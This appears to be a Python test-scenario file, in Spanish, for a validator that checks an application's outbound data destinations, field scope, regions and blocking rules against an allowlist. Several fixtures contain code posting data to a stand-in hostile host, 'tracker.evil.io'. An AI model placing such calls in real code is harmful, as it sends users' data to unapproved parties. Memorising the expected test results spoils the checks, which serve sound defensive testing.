"""Escenarios de validación de M10 (destinos y transferencias, SPEC §19)."""
from probe_live import app, egress_cases
from framework import Requirement, Scenario, ev_cases

CHECK = "M10"
TITLE = "M10: destinos y transferencias"
SPEC_SECTION = "§19"
TOOL = "validate_processing_destinations"

STRIPE = {"destination_key": "api.stripe.com", "fields": ["amount"], "region": "us", "region_source": "documented"}
PAY = {"src/pay.py": "import requests\nrequests.post('https://api.stripe.com/v1/charges')\n"}
OUT = {"case_id": "o", "kind": "outbound", "observations": {"destination": "api.stripe.com", "fields": ["amount"]}}
BLOCK = {"case_id": "b", "kind": "blocking_test", "observations": {"destination": "tracker.evil.io", "blocked_before_send": True}}
GOOD = [OUT, BLOCK]


def ev(cases, **kw):
    return {"traffic-cases.json": ev_cases("M10", cases, **kw)}


def ref(approved=None, **extra):
    return {"approved": [STRIPE] if approved is None else approved, **extra}


def obs(case, **o):
    return {**case, "observations": {**case["observations"], **o}}


def mk(code=PAY, cases=GOOD, approved=None, **extra):
    return dict(code=code, evidence=ev(cases), reference=ref(approved, **extra))


PROCESSOR = {**STRIPE, "role": "processor", "contact": "dpo@stripe.test", "incident_channel": "soc@stripe.test", "rights_channel": "derechos@stripe.test",
             "contract": {"object": "pagos", "duration": "24m", "purpose": "cobro", "data_types": ["tarjeta"], "data_subject_categories": ["clientes"], "rights_obligations": "anexo 2"}}

REQUIREMENTS = [
    Requirement("R1", "§19 ¶2", "Extraer destinos observables (URL, SDK, configuración) y compararlos con la allowlist; señalar destinos nuevos.", ("M10.UNREGISTERED_DESTINATION",)),
    Requirement("R2", "§19 ¶2", "Señalar cambios de alcance: los campos enviados están dentro del alcance aprobado del destino.", ("M10.DESTINATION_SCOPE_MISMATCH",)),
    Requirement("R3", "§19 ¶3 y ¶4", "Cada destino documenta su ubicación de tratamiento; no inferirla de DNS/IP ni de la sede del proveedor.", ("M10.UNKNOWN_PROCESSING_LOCATION", "M10.REGION_OUTSIDE_ALLOWED")),
    Requirement("R4", "§19 ¶2", "Un destino no aprobado se bloquea antes de enviar datos; una alerta posterior es detección, no prevención.", ("M10.UNAPPROVED_DESTINATION_NOT_BLOCKED",)),
    Requirement("R5", "§29 F08 (fuera de §19)", "Redirecciones, baja del proveedor y supervisión del encargado (contrato, contacto, vías de incidentes y derechos).",
                ("M10.REDIRECT_TO_FOREIGN_DESTINATION", "M10.CONFIG_ACTIVE_AFTER_EXIT", "M10.PROVIDER_CONTRACT_METADATA_INCOMPLETE", "M10.PROVIDER_OVERSIGHT_INCOMPLETE")),
    Requirement("R6", "§19 ¶2", "En prueba, comprobar si la aplicación o configuración existente bloquea un destino no aprobado antes de enviar datos sintéticos.", ()),
    Requirement("R7", "§19 ¶1 y §6", "Código dinámico no reconocible y ausencia de entradas: límite declarado, nunca `pass` por vacío.", ()),
    Requirement("R8", "§6 y §19", "Sin evidencia, de otra revisión o con plantillas sin completar no hay `pass`.", ()),
]

EVIDENCE = [
    ("`reference.M10.approved` (`destination_key`, `fields`, `region`, `region_source`, `role`, `contract`…)", "Operador", "R1–R5", "Sin allowlist todo destino observado queda no aprobado", "M10-V08"),
    ("Código/configuración del repositorio (URL literales y SDK)", "Repositorio examinado", "R1, R7", "Solo URL literales y SDK de la tabla", "M10-V06"),
    ("`traffic-cases.json` (`evidence-cases/1`; kinds `outbound`, `blocking_test`, `redirect`, `provider_exit`)", "Operador (ejecuta y reporta)", "R2, R4, R5", "Ausente: `DESTINATION_SCOPE_MISMATCH`/`UNAPPROVED_DESTINATION_NOT_BLOCKED` `not_executed`", "M10-V27"),
    ("`reference.M10.allowed_regions`", "Operador", "R3", "Sin lista no se evalúa `REGION_OUTSIDE_ALLOWED`", "M10-V16"),
    ("`reference.M10.sdk_table` (paquete → destino)", "Operador", "R1", "Sin ella, solo los 7 SDK incorporados", "M10-V09"),
]

NOTES = [
    "`REGION_OUTSIDE_ALLOWED`, `PROVIDER_CONTRACT_METADATA_INCOMPLETE` y `PROVIDER_OVERSIGHT_INCOMPLETE` son reglas de extensión (G12, art. 15 bis, F08.I05) y esperan aprobación de Legal; `REDIRECT_TO_FOREIGN_DESTINATION` y `CONFIG_ACTIVE_AFTER_EXIT` no están entre las cuatro reglas del SPEC §19.",
    "`UNREGISTERED_DESTINATION` aquí es `failed` ante un destino observado en código, mientras que M01 reporta la misma observación como `review_required`; el principio del proyecto es que un hallazgo de análisis estático es un candidato con revisión humana.",
    "`egress-probe` está registrada (2026-10-26): el verificador levanta un receptor local y comprueba si la aplicación envía al destino no aprobado (M10-V31 a V33); sin casos declarados evalúa el reporte aportado.",
]

SCENARIOS = [
    Scenario("M10-V01", "Destino en la allowlist, tráfico dentro de alcance y bloqueo previo del no aprobado", "correcto", "R1",
             "pass con las pruebas dinámicas etiquetadas como aportadas.",
             **mk(),
             expect_result="pass", expect_cases=(("M10.UNREGISTERED_DESTINATION", "passed"), ("M10.UNAPPROVED_DESTINATION_NOT_BLOCKED", "passed"))),
    Scenario("M10-V02", "URL de un destino no aprobado en el código", "defectuoso", "R1",
             "Un destino no aprobado se señala con localizador.",
             **mk(code={**PAY, "src/track.py": "import requests\nrequests.post('https://tracker.evil.io/p')\n"}),
             expect_result="fail", expect_cases=(("M10.UNREGISTERED_DESTINATION", "failed"),), showcase=True,
             expect_controls=(("C14", "fail"),)),
    Scenario("M10-V03", "SDK de analítica no aprobado", "defectuoso", "R1",
             "El SDK incorporado (sentry) se señala como destino no aprobado.",
             **mk(code={**PAY, "src/obs.py": "import sentry_sdk\nsentry_sdk.init(dsn=DSN)\n"}),
             expect_result="fail", expect_cases=(("M10.UNREGISTERED_DESTINATION", "failed"),)),
    Scenario("M10-V04", "URL que solo aparece en un comentario", "límite", "R1",
             "Un hallazgo de análisis estático es un candidato con revisión humana (`review_required`), no un fallo confirmado.",
             **mk(code={**PAY, "src/doc.py": "# ver https://docs.vendor-ejemplo.io/guide\nx = 1\n"}),
             expect_result="review_required", expect_cases=(("M10.UNREGISTERED_DESTINATION", "review_required"),), expect_no=(("M10.UNREGISTERED_DESTINATION", "failed"),)),
    Scenario("M10-V05", "Allowlist con destino comodín `*`", "límite", "R1",
             "Un comodín aprueba cualquier destino: se advierte (review_required) y no se aprueba en silencio.",
             **mk(code={**PAY, "src/track.py": "import requests\nrequests.post('https://tracker.evil.io/p')\n"}, approved=[{"destination_key": "*", "fields": ["amount"], "region": "us", "region_source": "documented"}]),
             expect_result="review_required", expect_cases=(("M10.UNREGISTERED_DESTINATION", "review_required"),), expect_no=(("M10.UNREGISTERED_DESTINATION", "passed"),)),
    Scenario("M10-V06", "Host construido a partir de una variable de entorno", "límite", "R7",
             "Código dinámico no reconocible: límite declarado; el `pass` solo cubre destinos reconocibles.",
             **mk(code={**PAY, "src/dyn.py": "import os, requests\nhost = os.environ['PAY_HOST']\nrequests.post(f'https://{host}/charge')\n"}),
             expect_result="pass", expect_limits=("sólo URL literales",)),
    Scenario("M10-V07", "Allowlist declarada pero repositorio sin código", "ausente", "R7",
             "Sin código examinado no puede afirmarse que los destinos estén controlados: inconclusive.",
             code={"README.md": "nada"}, evidence=ev(GOOD), reference=ref(),
             expect_result="inconclusive", expect_cases=(("M10.UNREGISTERED_DESTINATION", "inconclusive"),), expect_no=(("M10.UNREGISTERED_DESTINATION", "passed"),)),
    Scenario("M10-V08", "Sin allowlist ni destinos observados", "ausente", "R7",
             "Cero casos nunca aprueba.",
             code={"README.md": "nada"}, evidence=ev([]), reference={},
             expect_result="inconclusive", expect_cases=(("M10.UNREGISTERED_DESTINATION", "inconclusive"),), expect_no=(("M10.UNREGISTERED_DESTINATION", "passed"),)),
    Scenario("M10-V09", "Paquete asociado a un destino por la tabla del operador", "defectuoso", "R1",
             "review_required: el paquete es un indicio de destino no aprobado, no tráfico.",
             **mk(code={"src/a.py": "import stripe\n"}, cases=[obs(OUT, destination="api.other.com", fields=[]), BLOCK],
                approved=[{"destination_key": "api.other.com", "fields": [], "region": "us", "region_source": "documented"}], sdk_table={"stripe": "api.stripe.com"}),
             expect_result="review_required", expect_cases=(("M10.UNREGISTERED_DESTINATION", "review_required"),)),
    # ---------------- R2: alcance ----------------
    Scenario("M10-V10", "El destino recibe campos fuera del alcance aprobado", "defectuoso", "R2",
             "fail en M10.DESTINATION_SCOPE_MISMATCH.",
             **mk(cases=[obs(OUT, fields=["amount", "rut", "email"]), BLOCK]),
             expect_result="fail", expect_cases=(("M10.DESTINATION_SCOPE_MISMATCH", "failed"),)),
    Scenario("M10-V11", "Tráfico observado hacia un destino no aprobado", "defectuoso", "R2",
             "fail en M10.UNREGISTERED_DESTINATION a partir del tráfico aportado.",
             **mk(cases=[obs(OUT, destination="otro.example.net"), BLOCK]),
             expect_result="fail", expect_cases=(("M10.UNREGISTERED_DESTINATION", "failed"),)),
    Scenario("M10-V12", "Caso de tráfico sin la lista `fields`", "ausente", "R2",
             "Sin observar qué campos se enviaron no puede aprobarse el alcance: inconclusive.",
             **mk(cases=[{"case_id": "o", "kind": "outbound", "observations": {"destination": "api.stripe.com"}}, BLOCK]),
             expect_result="inconclusive", expect_cases=(("M10.DESTINATION_SCOPE_MISMATCH", "inconclusive"),)),
    # ---------------- R3: ubicación ----------------
    Scenario("M10-V13", "Ubicación inferida por DNS en lugar de documentada", "defectuoso", "R3",
             "review_required en M10.UNKNOWN_PROCESSING_LOCATION: la ubicación no se deduce de IP/DNS.",
             **mk(approved=[{**STRIPE, "region_source": "dns"}]),
             expect_result="review_required", expect_cases=(("M10.UNKNOWN_PROCESSING_LOCATION", "review_required"),)),
    Scenario("M10-V14", "Destino cuya réplica y subencargado están fuera de las regiones permitidas", "defectuoso", "R3",
             "review_required en M10.REGION_OUTSIDE_ALLOWED (candidato a transferencia internacional; la decisión es humana).",
             **mk(approved=[{**STRIPE, "replication_regions": ["eu"], "subprocessors": [{"name": "cdn-x", "region": "sg"}]}], allowed_regions=["us", "eu"]),
             expect_result="review_required", expect_cases=(("M10.REGION_OUTSIDE_ALLOWED", "review_required"),)),
    Scenario("M10-V15", "Región principal no documentada con `allowed_regions` aportado", "ausente", "R3",
             "inconclusive: la ubicación no se infiere.",
             **mk(approved=[{"destination_key": "api.stripe.com", "fields": ["amount"]}], allowed_regions=["us"]),
             expect_result="review_required", expect_cases=(("M10.REGION_OUTSIDE_ALLOWED", "inconclusive"), ("M10.UNKNOWN_PROCESSING_LOCATION", "review_required"))),
    Scenario("M10-V16", "Sin `allowed_regions` en la referencia", "ausente", "R3",
             "La regla de regiones permitidas no se evalúa (es condicional).",
             **mk(),
             expect_result="pass", expect_no=(("M10.REGION_OUTSIDE_ALLOWED", "passed"), ("M10.REGION_OUTSIDE_ALLOWED", "review_required"))),
    # ---------------- R4/R6: bloqueo ----------------
    Scenario("M10-V17", "El destino no aprobado no se bloquea y solo hay alerta posterior", "defectuoso", "R4",
             "fail: una alerta posterior es detección, no prevención.",
             **mk(cases=[OUT, obs(BLOCK, blocked_before_send=False, alert_after=True)]),
             expect_result="fail", expect_cases=(("M10.UNAPPROVED_DESTINATION_NOT_BLOCKED", "failed"),)),
    Scenario("M10-V18", "Sin caso de bloqueo en la evidencia", "ausente", "R4",
             "inconclusive: sin ensayo de bloqueo no hay veredicto.",
             **mk(cases=[OUT]),
             expect_result="inconclusive", expect_cases=(("M10.UNAPPROVED_DESTINATION_NOT_BLOCKED", "not_executed"),), expect_no=(("M10.UNAPPROVED_DESTINATION_NOT_BLOCKED", "passed"),)),
    Scenario("M10-V19", "Modo isolated_test sin casos de sonda declarados", "límite", "R6",
             "Comprobar que la aplicación bloquea un destino no aprobado antes de enviar datos sintéticos; sin casos declarados ni objetivo autorizado se declara y no cierra.",
             active_tests=True, **mk(),
             expect_result="inconclusive", expect_cases=(("M10.UNAPPROVED_DESTINATION_NOT_BLOCKED", "not_executed"), ("M10.UNAPPROVED_DESTINATION_NOT_BLOCKED", "passed"))),
    # ---------------- R5: redirección, baja, encargado ----------------
    Scenario("M10-V20", "Redirección que termina en un destino no aprobado", "defectuoso", "R5",
             "fail en M10.REDIRECT_TO_FOREIGN_DESTINATION.",
             **mk(cases=GOOD + [{"case_id": "r", "kind": "redirect", "observations": {"final_destination": "evil.example.net"}}]),
             expect_result="fail", expect_cases=(("M10.REDIRECT_TO_FOREIGN_DESTINATION", "failed"),)),
    Scenario("M10-V21", "Redirección sin destino final observado", "ausente", "R5",
             "inconclusive.",
             **mk(cases=GOOD + [{"case_id": "r", "kind": "redirect", "observations": {}}]),
             expect_result="inconclusive", expect_cases=(("M10.REDIRECT_TO_FOREIGN_DESTINATION", "inconclusive"),)),
    Scenario("M10-V22", "Configuración y credenciales activas tras la baja del proveedor", "defectuoso", "R5",
             "fail en M10.CONFIG_ACTIVE_AFTER_EXIT.",
             **mk(cases=GOOD + [{"case_id": "x", "kind": "provider_exit", "observations": {"old_config_active": True, "credentials_valid": True}}]),
             expect_result="fail", expect_cases=(("M10.CONFIG_ACTIVE_AFTER_EXIT", "failed"),)),
    Scenario("M10-V23", "Encargado con contrato incompleto y subencargados sin autorización", "defectuoso", "R5",
             "review_required en M10.PROVIDER_CONTRACT_METADATA_INCOMPLETE.",
             **mk(approved=[{**PROCESSOR, "contract": {"object": "pagos"}, "subprocessors": [{"name": "cdn-x", "region": "us"}]}]),
             expect_result="review_required", expect_cases=(("M10.PROVIDER_CONTRACT_METADATA_INCOMPLETE", "review_required"),)),
    Scenario("M10-V24", "Encargado sin contacto ni vías de incidentes y derechos", "defectuoso", "R5",
             "review_required en M10.PROVIDER_OVERSIGHT_INCOMPLETE.",
             **mk(approved=[{k: v for k, v in PROCESSOR.items() if k not in ("contact", "incident_channel", "rights_channel")}]),
             expect_result="review_required", expect_cases=(("M10.PROVIDER_OVERSIGHT_INCOMPLETE", "review_required"),)),
    Scenario("M10-V25", "Proveedor sin `role: processor` y sin contrato", "límite", "R5",
             "Un destino sin `role` no se evalúa en contrato y supervisión: se declara como límite.",
             **mk(approved=[{k: v for k, v in STRIPE.items()}]),
             expect_result="pass", expect_limits=("sin `role` declarado",),
             expect_no=(("M10.PROVIDER_CONTRACT_METADATA_INCOMPLETE", "review_required"), ("M10.PROVIDER_CONTRACT_METADATA_INCOMPLETE", "passed"))),
    Scenario("M10-V26", "Encargado con contrato, contacto y vías completos", "correcto", "R5",
             "pass en contrato y supervisión (la suficiencia jurídica es humana).",
             **mk(approved=[PROCESSOR]),
             expect_result="pass", expect_cases=(("M10.PROVIDER_CONTRACT_METADATA_INCOMPLETE", "passed"), ("M10.PROVIDER_OVERSIGHT_INCOMPLETE", "passed"))),
    # ---------------- ausencias ----------------
    Scenario("M10-V27", "Sin `traffic-cases.json`", "ausente", "R8",
             "Cero casos dinámicos nunca aprueba.",
             code=PAY, reference=ref(),
             expect_result="inconclusive", expect_cases=(("M10.UNAPPROVED_DESTINATION_NOT_BLOCKED", "not_executed"),), expect_no=(("M10.UNAPPROVED_DESTINATION_NOT_BLOCKED", "passed"),)),
    Scenario("M10-V28", "Evidencia de otra revisión", "ausente", "R8",
             "inconclusive: no se hereda.",
             code=PAY, evidence=ev(GOOD, revision="otra"), reference=ref(),
             expect_result="inconclusive", expect_cases=(("M10.DESTINATION_SCOPE_MISMATCH", "inconclusive"),)),
    Scenario("M10-V29", "Plantillas sin completar", "ausente", "R8",
             "Las plantillas se descartan; nunca `pass`.",
             code=PAY, evidence=ev([{**c, "template": True} for c in GOOD]), reference=ref(),
             expect_result="inconclusive", expect_no=(("M10.UNAPPROVED_DESTINATION_NOT_BLOCKED", "passed"),)),
    Scenario("M10-V30", "Caso con `kind` desconocido", "límite", "R8",
             "Se ignora y se declara.",
             **mk(cases=GOOD + [{"case_id": "z", "kind": "inventado", "observations": {}}]),
             expect_result="pass", expect_limits=("kind desconocido",)),
    # ---------------- sonda egress-probe: receptor local que controla el verificador ----------------
    Scenario("M10-V31", "Sonda real: el destino no aprobado se bloquea antes de enviar", "correcto", "R6",
             "pass con origen `executed_by_verifier`: el receptor local del verificador no recibe nada del destino no aprobado y el destino aprobado recibe solo los campos autorizados.",
             active_tests=True, code={"src/a.py": "x = 1\n"}, reference=ref([{"destination_key": "127.0.0.1:*", "fields": ["amount"], "region": "us", "region_source": "documented"}]),
             live=app(cases=egress_cases()), live_note="Aplicación sintética local con `/integrations/send`; el verificador levanta un receptor en loopback y lo usa como destino aprobado o no aprobado.",
             expect_result="pass", expect_origins=(("M10.UNAPPROVED_DESTINATION_NOT_BLOCKED", "executed_by_verifier"), ("M10.DESTINATION_SCOPE_MISMATCH", "executed_by_verifier"))),
    Scenario("M10-V32", "Sonda real: la aplicación envía datos al destino no aprobado", "defectuoso", "R4",
             "fail en M10.UNAPPROVED_DESTINATION_NOT_BLOCKED: el receptor del verificador recibió la petición.",
             active_tests=True, code={"src/a.py": "x = 1\n"}, reference=ref([{"destination_key": "127.0.0.1:*", "fields": ["amount"], "region": "us", "region_source": "documented"}]),
             live=app("egress", cases=egress_cases()),
             expect_result="fail", expect_cases=(("M10.UNAPPROVED_DESTINATION_NOT_BLOCKED", "failed"),)),
    Scenario("M10-V33", "Sonda real: el destino aprobado recibe campos fuera de alcance", "defectuoso", "R2",
             "fail en M10.DESTINATION_SCOPE_MISMATCH: el cuerpo recibido incluye `rut`.",
             active_tests=True, code={"src/a.py": "x = 1\n"}, reference=ref([{"destination_key": "127.0.0.1:*", "fields": ["amount"], "region": "us", "region_source": "documented"}]),
             live=app("overshare", cases=egress_cases()),
             expect_result="fail", expect_cases=(("M10.DESTINATION_SCOPE_MISMATCH", "failed"),), forbid_in_report=("11.111.111-1",)),
    # ---------------- pares de aserciones: favorables y ausencias (2026-12) ----------------
    Scenario("M10-V34", "Tráfico aportado hacia el destino aprobado con campos dentro del alcance", "correcto", "R2",
             "passed en M10.DESTINATION_SCOPE_MISMATCH (evidencia aportada).",
             **mk(),
             expect_result="pass", expect_cases=(("M10.DESTINATION_SCOPE_MISMATCH", "passed"),), expect_no=(("M10.DESTINATION_SCOPE_MISMATCH", "failed"),)),
    Scenario("M10-V35", "Destino aprobado con región documentada", "correcto", "R3",
             "passed en M10.UNKNOWN_PROCESSING_LOCATION: la región la documenta el operador (no se infiere de DNS/IP).",
             **mk(),
             expect_result="pass", expect_cases=(("M10.UNKNOWN_PROCESSING_LOCATION", "passed"),), expect_no=(("M10.UNKNOWN_PROCESSING_LOCATION", "review_required"),)),
    Scenario("M10-V36", "Región principal y réplica dentro de las regiones permitidas", "correcto", "R3",
             "passed en M10.REGION_OUTSIDE_ALLOWED (la decisión sobre transferencias es humana).",
             **mk(approved=[{**STRIPE, "replication_regions": ["eu"]}], allowed_regions=["us", "eu"]),
             expect_result="pass", expect_cases=(("M10.REGION_OUTSIDE_ALLOWED", "passed"),), expect_no=(("M10.REGION_OUTSIDE_ALLOWED", "review_required"),)),
    Scenario("M10-V37", "Baja sintética del proveedor con configuración y credenciales retiradas", "correcto", "R5",
             "passed en M10.CONFIG_ACTIVE_AFTER_EXIT (evidencia aportada).",
             **mk(cases=GOOD + [{"case_id": "x", "kind": "provider_exit", "observations": {"old_config_active": False, "credentials_valid": False}}]),
             expect_result="pass", expect_cases=(("M10.CONFIG_ACTIVE_AFTER_EXIT", "passed"),), expect_no=(("M10.CONFIG_ACTIVE_AFTER_EXIT", "failed"),)),
    Scenario("M10-V38", "Caso de baja del proveedor sin observaciones", "ausente", "R5",
             "Sin observar configuración ni credenciales tras la baja no puede aprobarse: inconclusive.",
             **mk(cases=GOOD + [{"case_id": "x", "kind": "provider_exit", "observations": {}}]),
             # Brecha corregida (2026-12-15, aprobada): antes `pass` con el caso `passed` (conforms=False, m10_destinations.py:171-172).
             expect_result="inconclusive", expect_cases=(("M10.CONFIG_ACTIVE_AFTER_EXIT", "inconclusive"),),
             expect_no=(("M10.CONFIG_ACTIVE_AFTER_EXIT", "passed"), ("M10.CONFIG_ACTIVE_AFTER_EXIT", "failed"))),
    Scenario("M10-V39", "Redirección aportada que termina en un destino aprobado", "correcto", "R5",
             "passed en M10.REDIRECT_TO_FOREIGN_DESTINATION sobre evidencia aportada (egress-probe no produce `redirect`; la regla no declara sonda).",
             **mk(cases=GOOD + [{"case_id": "r", "kind": "redirect", "observations": {"final_destination": "api.stripe.com"}}]),
             expect_result="pass", expect_cases=(("M10.REDIRECT_TO_FOREIGN_DESTINATION", "passed"),),
             expect_origins=(("M10.REDIRECT_TO_FOREIGN_DESTINATION", "provided_report"),),
             expect_no=(("M10.REDIRECT_TO_FOREIGN_DESTINATION", "failed"),)),
    Scenario("M10-V40", "Baja con configuración retirada pero sin observar las credenciales", "ausente", "R5",
             "Una observación parcial favorable no basta: falta `credentials_valid`, inconclusive y nunca `passed`.",
             **mk(cases=GOOD + [{"case_id": "x", "kind": "provider_exit", "observations": {"old_config_active": False}}]),
             expect_result="inconclusive", expect_cases=(("M10.CONFIG_ACTIVE_AFTER_EXIT", "inconclusive"),),
             expect_no=(("M10.CONFIG_ACTIVE_AFTER_EXIT", "passed"),)),
    Scenario("M10-V41", "Baja con credenciales aún válidas y configuración sin observar", "defectuoso", "R5",
             "Una credencial activa observada falla aunque falte la otra observación: la ausencia no oculta un defecto demostrado.",
             **mk(cases=GOOD + [{"case_id": "x", "kind": "provider_exit", "observations": {"credentials_valid": True}}]),
             expect_result="fail", expect_cases=(("M10.CONFIG_ACTIVE_AFTER_EXIT", "failed"),),
             expect_no=(("M10.CONFIG_ACTIVE_AFTER_EXIT", "passed"), ("M10.CONFIG_ACTIVE_AFTER_EXIT", "inconclusive"))),
]
